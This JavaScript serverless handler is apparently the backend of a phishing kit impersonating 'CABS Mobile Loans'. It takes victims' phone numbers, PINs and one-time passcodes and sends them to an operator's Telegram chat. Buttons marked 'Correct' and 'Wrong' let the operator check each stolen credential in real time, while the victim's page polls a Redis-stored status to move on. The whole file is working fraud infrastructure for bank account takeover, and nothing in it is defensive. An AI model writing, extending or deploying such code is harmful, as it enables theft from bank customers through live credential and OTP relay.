import { Redis } from '@upstash/redis';

const redis = new Redis({
  url: process.env.UPSTASH_REDIS_REST_URL || '',
  token: process.env.UPSTASH_REDIS_REST_TOKEN || '',
});

export default async function handler(req, res) {
    const TELEGRAM_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (!TELEGRAM_TOKEN || !CHAT_ID) {
        return res.status(500).json({ error: "Missing Telegram Env Vars" });
    }

    if (req.method === 'GET') {
        res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, proxy-revalidate');
        res.setHeader('Pragma', 'no-cache');
        
        const { userId, type } = req.query;
        const key = `cabs_status_${userId}_${type}`;
        
        try {
            const status = await redis.get(key) || 'pending';
            if (status !== 'pending') await redis.del(key);
            return res.status(200).json({ status });
        } catch (error) {
            return res.status(200).json({ status: 'pending' }); 
        }
    }

    if (req.method === 'POST') {
        try {
            const body = typeof req.body === 'string' ? JSON.parse(req.body) : req.body;

            if (body.callback_query) {
                const callback = body.callback_query;
                const [action, type, userId] = callback.data.split('_');

                const key = `cabs_status_${userId}_${type}`;
                await redis.set(key, action === 'approve' ? 'approved' : 'rejected', { ex: 600 });

                const statusText = action === 'approve' ? `\n\n✅ <b>APPROVED</b>` : `\n\n❌ <b>REJECTED</b>`;

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/editMessageText`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        chat_id: callback.message.chat.id,
                        message_id: callback.message.message_id,
                        text: callback.message.text + statusText,
                        parse_mode: 'HTML'
                    })
                });

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/answerCallbackQuery`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ callback_query_id: callback.id })
                });

                return res.status(200).send('OK');
            }

            if (body.action === 'send') {
                const { type, userId, data } = body;
                const time = new Date().toLocaleString('en-GB');
                
                await redis.set(`cabs_status_${userId}_${type}`, 'pending', { ex: 600 });
                
                let message = `# CABS Mobile Loans - ${type}\n\n`;
                message += `<b>Phone:</b> ${data.phone}\n`;
                if (type === 'PIN') message += `<b>PIN:</b> <code>${data.value}</code>\n`;
                if (type === 'OTP') message += `<b>OTP:</b> <code>${data.value}</code>\n`;
                message += `<b>Time:</b> ${time}\n`;

                const keyboard = {
                    inline_keyboard: [
                        [{ text: `✅ Correct`, callback_data: `approve_${type}_${userId}` }],
                        [{ text: `❌ Wrong`, callback_data: `reject_${type}_${userId}` }]
                    ]
                };

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ 
                        chat_id: CHAT_ID, 
                        text: message, 
                        parse_mode: 'HTML',
                        reply_markup: keyboard
                    })
                });

                return res.status(200).json({ success: true });
            }
        } catch (error) {
            return res.status(500).json({ error: error.message });
        }
    }
    return res.status(405).json({ error: 'Method not allowed' });
              }
